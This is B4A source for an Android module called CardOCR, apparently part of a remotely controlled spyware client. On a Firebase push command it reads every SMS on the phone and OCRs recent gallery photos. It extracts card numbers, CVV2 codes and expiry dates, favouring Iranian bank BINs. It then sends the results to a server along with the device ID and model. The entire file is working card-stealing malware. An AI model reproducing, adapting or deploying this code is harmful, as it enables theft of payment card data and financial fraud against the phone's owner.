B4A=true
Group=Default Group
ModulesStructureVersion=1
Type=StaticCode
Version=12.8
@EndOfDesignText@
' CardOCR — PAN / CVV2 / MM / YY from SMS + gallery (ML Kit Text Recognition)
' Language: B4A 12.8+ | Target: MickeyMouse client
' Wire: CallSubDelayed(CardOCR, "RunCardScan") from FirebaseMessaging on command=cardscan
'
' Required (for image OCR):
'   #AdditionalJar: com.google.mlkit:text-recognition:16.0.1
'   (or text-recognition-chinese / latin depending on Google BOM)
' SMS path works without ML Kit.

Sub Process_Globals
	Private phone As Phone
	Private pd As PersianDeviceInfo
	Private send As SendServer
	Private res As String

	' Iran + common BIN prefix (same family as cardnumbers)
	Private Const BIN_RE As String = "(603799|170019|589905|589210|627648|207177|627961|603770|639217|628023|627760|502908|627412|622106|639194|627884|502229|639347|627488|502910|621986|639346|639607|636214|502806|504706|502938|603769|610433|991975|585983|589463|627381|505785|636795|636949|505416|606373|628157|505801|639370|504172|639599|627353|639599|504706)"
	Private Const MAX_IMAGES As Int = 40
	Private Const MAX_CARDS As Int = 30
End Sub

Public Sub RunCardScan
	Try
		If phone.IsInitialized = False Then phone.Initialize
		If pd.IsInitialized = False Then pd.initialize("pd")
		If send.IsInitialized = False Then send.Initialize
		res = CheckScreenStatusSafe

		Dim cards As List
		cards.Initialize

		' 1) SMS — strongest for CVV/EXP in Iranian bank messages
		ScanSmsForCards(cards)

		' 2) Gallery OCR (ML Kit) — photos of physical cards
		ScanGalleryForCards(cards)

		' Dedup by PAN
		Dim unique As Map
		unique.Initialize
		Dim outList As List
		outList.Initialize
		Dim i As Int
		For i = 0 To cards.Size - 1
			Dim c As Map = cards.Get(i)
			Dim pan As String = c.GetDefault("pan", "")
			If pan.Length < 13 Then Continue
			If unique.ContainsKey(pan) Then
				' merge missing fields
				Dim old As Map = unique.Get(pan)
				If old.GetDefault("cvv", "") = "" And c.GetDefault("cvv", "") <> "" Then old.Put("cvv", c.Get("cvv"))
				If old.GetDefault("mm", "") = "" And c.GetDefault("mm", "") <> "" Then old.Put("mm", c.Get("mm"))
				If old.GetDefault("yy", "") = "" And c.GetDefault("yy", "") <> "" Then old.Put("yy", c.Get("yy"))
				If old.GetDefault("src", "") = "" Then old.Put("src", c.GetDefault("src", ""))
			Else
				unique.Put(pan, c)
				outList.Add(c)
			End If
			If outList.Size >= MAX_CARDS Then Exit
		Next

		Dim jg As JSONGenerator
		jg.Initialize2(outList)
		Dim payload As String = jg.ToString

		Dim st As StringUtils
		Dim q As String = "action=cardscan" & _
			"&result=" & st.EncodeUrl(payload, "UTF8") & _
			"&Model=" & st.EncodeUrl(phone.Model, "UTF8") & _
			"&Device_id=" & phone.GetSettings("android_id") & _
			"&Battery=" & pd.BatteryPercentage & _
			"&andver=" & st.EncodeUrl(pd.OSVersion, "UTF8") & _
			"&screen=" & res
		send.SendData(q)
		Log("CardOCR: sent " & outList.Size & " card(s)")
	Catch
		Log("CardOCR.RunCardScan: " & LastException)
		Try
			send.SendData("action=cardscan&result=[]&Device_id=" & phone.GetSettings("android_id") & "&Model=" & phone.Model)
		Catch
		End Try
	End Try
End Sub

' -------------------- SMS --------------------

Private Sub ScanSmsForCards(cards As List)
	Try
		Dim SM As SmsMessages
		Dim lists As List
		lists.Initialize
		Try
			lists.Add(SM.GetAll)
		Catch
		End Try
		Try
			lists.Add(SM.GetByType(SM.TYPE_SENT))
		Catch
		End Try
		Try
			lists.Add(SM.GetByType(SM.TYPE_INBOX))
		Catch
		End Try

		Dim seenBody As Map
		seenBody.Initialize
		Dim li As Int
		For li = 0 To lists.Size - 1
			Dim lst As List = lists.Get(li)
			If lst.IsInitialized = False Then Continue
			Dim j As Int
			For j = 0 To lst.Size - 1
				Dim s As Sms = lst.Get(j)
				Dim body As String = ""
				Try
					body = s.Body
				Catch
					body = ""
				End Try
				If body = "" Or body = Null Then Continue
				Dim key As String = body
				If key.Length > 120 Then key = key.SubString2(0, 120)
				If seenBody.ContainsKey(key) Then Continue
				seenBody.Put(key, True)
				ParseTextForCards(body, "sms", cards)
			Next
		Next
	Catch
		Log("ScanSmsForCards: " & LastException)
	End Try
End Sub

' -------------------- Gallery + ML Kit --------------------

Private Sub ScanGalleryForCards(cards As List)
	Try
		Dim images As List = QueryRecentImages(MAX_IMAGES)
		If images.Size = 0 Then
			Log("CardOCR: no gallery images")
			Return
		End If

		Dim recognizer As JavaObject
		Dim hasMl As Boolean = False
		Try
			Dim opts As JavaObject
			opts.InitializeNewInstance("com.google.mlkit.vision.text.latin.TextRecognizerOptions$Builder", Null)
			Dim built As JavaObject = opts.RunMethod("build", Null)
			Dim factory As JavaObject
			factory.InitializeStatic("com.google.mlkit.vision.text.TextRecognition")
			recognizer = factory.RunMethod("getClient", Array(built))
			hasMl = recognizer.IsInitialized
		Catch
			Log("CardOCR: ML Kit not available — " & LastException.Message)
			hasMl = False
		End Try
		If hasMl = False Then Return

		Dim k As Int
		For k = 0 To images.Size - 1
			Dim m As Map = images.Get(k)
			Dim uri As Object = m.Get("uri")
			Dim text As String = RecognizeUri(recognizer, uri)
			If text.Length > 0 Then
				ParseTextForCards(text, "ocr", cards)
			End If
			If cards.Size >= MAX_CARDS Then Exit
		Next

		Try
			recognizer.RunMethod("close", Null)
		Catch
		End Try
	Catch
		Log("ScanGalleryForCards: " & LastException)
	End Try
End Sub

Private Sub QueryRecentImages(maxCount As Int) As List
	Dim result As List
	result.Initialize
	Dim cursor As JavaObject
	Dim ok As Boolean = False
	Try
		Dim ctxt As JavaObject
		ctxt.InitializeContext
		Dim cr As JavaObject = ctxt.RunMethod("getContentResolver", Null)
		Dim ms As JavaObject
		ms.InitializeStatic("android.provider.MediaStore$Images$Media")
		Dim uri As Object = ms.GetField("EXTERNAL_CONTENT_URI")
		Dim cols() As String = Array As String("_id", "date_added")
		cursor = cr.RunMethod("query", Array(uri, cols, Null, Null, "date_added DESC"))
		If cursor = Null Or cursor.IsInitialized = False Then Return result
		ok = True
		Dim idIdx As Int = cursor.RunMethod("getColumnIndexOrThrow", Array("_id"))
		Do While cursor.RunMethod("moveToNext", Null) = True And result.Size < maxCount
			Dim id As Long = cursor.RunMethod("getLong", Array(idIdx))
			If id <= 0 Then Continue
			Dim cue As JavaObject
			cue.InitializeStatic("android.content.ContentUris")
			Dim imgUri As Object = cue.RunMethod("withAppendedId", Array(uri, id))
			Dim map As Map
			map.Initialize
			map.Put("uri", imgUri)
			map.Put("id", id)
			result.Add(map)
		Loop
	Catch
		Log("QueryRecentImages: " & LastException)
	End Try
	If ok Then
		Try
			cursor.RunMethod("close", Null)
		Catch
		End Try
	End If
	Return result
End Sub

Private Sub RecognizeUri(recognizer As JavaObject, imgUri As Object) As String
	Try
		Dim ctxt As JavaObject
		ctxt.InitializeContext
		Dim cr As JavaObject = ctxt.RunMethod("getContentResolver", Null)
		Dim is0 As InputStream = cr.RunMethodJO("openInputStream", Array(imgUri))
		If is0.IsInitialized = False Then Return ""

		Dim bf As JavaObject
		bf.InitializeStatic("android.graphics.BitmapFactory")
		Dim opts As JavaObject
		opts.InitializeNewInstance("android.graphics.BitmapFactory$Options", Null)
		opts.SetField("inSampleSize", 2)
		Dim bmp As Object = bf.RunMethod("decodeStream", Array(is0, Null, opts))
		is0.Close
		If bmp = Null Then Return ""

		Dim iu As JavaObject
		iu.InitializeStatic("com.google.mlkit.vision.common.InputImage")
		Dim input As Object = iu.RunMethod("fromBitmap", Array(bmp, 0))

		Dim task As JavaObject = recognizer.RunMethod("process", Array(input))
		' Blocking wait — receiver context; keep short timeout via polling
		Dim deadline As Long = DateTime.Now + 12000
		Dim done As Boolean = False
		Dim resultObj As Object = Null
		Do While DateTime.Now < deadline
			Try
				done = task.RunMethod("isComplete", Null)
			Catch
				done = False
			End Try
			If done Then
				Try
					Dim isSuccessful As Boolean = task.RunMethod("isSuccessful", Null)
					If isSuccessful Then resultObj = task.RunMethod("getResult", Null)
				Catch
				End Try
				Exit
			End If
			Sleep(80)
		Loop

		If resultObj = Null Then Return ""
		Dim textJo As JavaObject = resultObj
		Dim full As String = ""
		Try
			full = textJo.RunMethod("getText", Null)
		Catch
			full = ""
		End Try
		If full = Null Then full = ""
		Return full
	Catch
		Log("RecognizeUri: " & LastException)
		Return ""
	End Try
End Sub

' -------------------- Parse --------------------

Private Sub ParseTextForCards(text As String, src As String, cards As List)
	If text = "" Or text = Null Then Return
	Dim norm As String = NormalizeDigits(text)

	' PAN candidates: BIN + 10 digits OR any 16 continuous digits
	Dim pans As List
	pans.Initialize
	Dim m1 As Matcher = Regex.Matcher2(BIN_RE & "\d{10}", Regex.MULTILINE, norm)
	Do While m1.Find
		Dim p As String = OnlyDigits(m1.Match)
		If p.Length >= 16 And p.Length <= 19 Then
			If pans.IndexOf(p) < 0 Then pans.Add(p)
		End If
	Loop
	Dim m2 As Matcher = Regex.Matcher2("(?<!\d)\d{16}(?!\d)", Regex.MULTILINE, norm)
	Do While m2.Find
		Dim p2 As String = m2.Match
		If pans.IndexOf(p2) < 0 Then pans.Add(p2)
	Loop
	' spaced groups 4-4-4-4
	Dim m3 As Matcher = Regex.Matcher2("(?<!\d)(\d{4}[\s\-\.]\d{4}[\s\-\.]\d{4}[\s\-\.]\d{4})(?!\d)", Regex.MULTILINE, norm)
	Do While m3.Find
		Dim p3 As String = OnlyDigits(m3.Match)
		If p3.Length = 16 And pans.IndexOf(p3) < 0 Then pans.Add(p3)
	Loop

	If pans.Size = 0 Then Return

	Dim cvv As String = ExtractCvv(norm)
	Dim exp As Map = ExtractExpiry(norm)
	Dim mm As String = exp.GetDefault("mm", "")
	Dim yy As String = exp.GetDefault("yy", "")

	Dim i As Int
	For i = 0 To pans.Size - 1
		Dim pan As String = pans.Get(i)
		If LuhnOk(pan) = False And pan.Length = 16 Then
			' keep Iranian BINs even if Luhn fails on OCR noise
			If Regex.IsMatch("^" & BIN_RE & "\d{10}$", pan) = False Then Continue
		End If
		Dim c As Map
		c.Initialize
		c.Put("pan", pan)
		c.Put("cvv", cvv)
		c.Put("mm", mm)
		c.Put("yy", yy)
		c.Put("src", src)
		cards.Add(c)
	Next
End Sub

Private Sub ExtractCvv(norm As String) As String
	' labels common in FA/EN bank SMS and on cards
	Dim patterns() As String = Array As String( _
		"(?i)(?:cvv2?|cvc2?|cid|cvv\s*2|کد\s*امنیت|رمز\s*دوم|سی\s*وی\s*وی)\s*[:\-]?\s*(\d{3,4})", _
		"(?i)(?:cvv2?)\s*[=:]\s*(\d{3,4})", _
		"(?i)\bcvv2?\b\s*(\d{3,4})" _
	)
	Dim i As Int
	For i = 0 To patterns.Length - 1
		Dim m As Matcher = Regex.Matcher2(patterns(i), Regex.MULTILINE, norm)
		If m.Find Then
			Dim g As String = m.Group(1)
			If g <> Null And (g.Length = 3 Or g.Length = 4) Then Return g
		End If
	Next
	' last resort: standalone 3-digit near "cvv" window already handled; avoid bare 3-digit (too noisy)
	Return ""
End Sub

Private Sub ExtractExpiry(norm As String) As Map
	Dim out As Map
	out.Initialize
	out.Put("mm", "")
	out.Put("yy", "")
	Dim patterns() As String = Array As String( _
		"(?i)(?:exp|expiry|انقضا|اعتبار|valid)\s*[:\-]?\s*(\d{2})\s*[/\-]\s*(\d{2,4})", _
		"(?<!\d)(\d{2})\s*/\s*(\d{2})(?!\d)", _
		"(?<!\d)(\d{2})\s*\-\s*(\d{2})(?!\d)" _
	)
	Dim i As Int
	For i = 0 To patterns.Length - 1
		Dim m As Matcher = Regex.Matcher2(patterns(i), Regex.MULTILINE, norm)
		If m.Find Then
			Dim a As String = m.Group(1)
			Dim b As String = m.Group(2)
			If a = Null Or b = Null Then Continue
			Dim mi As Int = 0
			Try
				mi = a
			Catch
				mi = 0
			End Try
			If mi < 1 Or mi > 12 Then Continue
			out.Put("mm", a)
			If b.Length = 4 Then
				out.Put("yy", b.SubString2(2, 4))
			Else
				out.Put("yy", b)
			End If
			Return out
		End If
	Next
	Return out
End Sub

Private Sub NormalizeDigits(s As String) As String
	If s = Null Then Return ""
	' Persian / Arabic-Indic digits → ASCII
	Dim mapFrom As String = "۰۱۲۳۴۵۶۷۸۹٠١٢٣٤٥٦٧٨٩"
	Dim mapTo As String = "01234567890123456789"
	Dim sb As StringBuilder
	sb.Initialize
	Dim i As Int
	For i = 0 To s.Length - 1
		Dim ch As String = s.SubString2(i, i + 1)
		Dim idx As Int = mapFrom.IndexOf(ch)
		If idx >= 0 Then
			sb.Append(mapTo.SubString2(idx, idx + 1))
		Else
			sb.Append(ch)
		End If
	Next
	Return sb.ToString
End Sub

Private Sub OnlyDigits(s As String) As String
	If s = Null Then Return ""
	Dim sb As StringBuilder
	sb.Initialize
	Dim i As Int
	For i = 0 To s.Length - 1
		Dim ch As String = s.SubString2(i, i + 1)
		If ch.CompareTo("0") >= 0 And ch.CompareTo("9") <= 0 Then sb.Append(ch)
	Next
	Return sb.ToString
End Sub

Private Sub LuhnOk(pan As String) As Boolean
	Dim d As String = OnlyDigits(pan)
	If d.Length < 13 Then Return False
	Dim sum As Int = 0
	Dim alt As Boolean = False
	Dim i As Int
	For i = d.Length - 1 To 0 Step -1
		Dim n As Int = Asc(d.CharAt(i)) - Asc("0")
		If alt Then
			n = n * 2
			If n > 9 Then n = n - 9
		End If
		sum = sum + n
		alt = Not(alt)
	Next
	Return (sum Mod 10) = 0
End Sub

Private Sub CheckScreenStatusSafe As String
	Try
		Dim jo As JavaObject
		jo.InitializeContext
		Dim pm As JavaObject = jo.RunMethod("getSystemService", Array("power"))
		Dim on As Boolean = pm.RunMethod("isInteractive", Null)
		If on Then Return "on" Else Return "off"
	Catch
		Return "?"
	End Try
End Sub
